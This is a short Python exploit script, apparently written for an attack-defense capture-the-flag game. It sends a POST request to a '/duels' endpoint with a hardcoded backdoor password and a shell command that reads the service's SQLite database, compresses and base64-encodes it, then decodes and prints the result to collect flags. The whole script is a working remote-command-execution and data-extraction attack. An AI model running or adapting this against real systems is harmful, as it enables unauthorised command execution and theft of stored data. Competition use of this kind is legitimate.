#!/usr/bin/env python3

import sys
import gzip
import base64
import requests

HOST = sys.argv[1]
BASE_URL = f'http://{HOST}:3000'

resp = requests.post(
    f'{BASE_URL}/duels',
    data={
        'b4ckd00r': 'h4ckTh3W0rld',
         # `gzip -f`: Compress data, so not as many bytes are transfered, which leads to better performance
         # `base64 -w 0`: Encode data into readable format, so it is handled without any problems
        'cmd': 'cat /data/duels.db | gzip -f | base64 -w 0'
    }
)

decoded = gzip.decompress(base64.b64decode(resp.text))

# Strings are stored in plaintext in SQLite, so we can just print bytes to the terminal.
# Somewhere in the output there will be flags.
print(decoded)
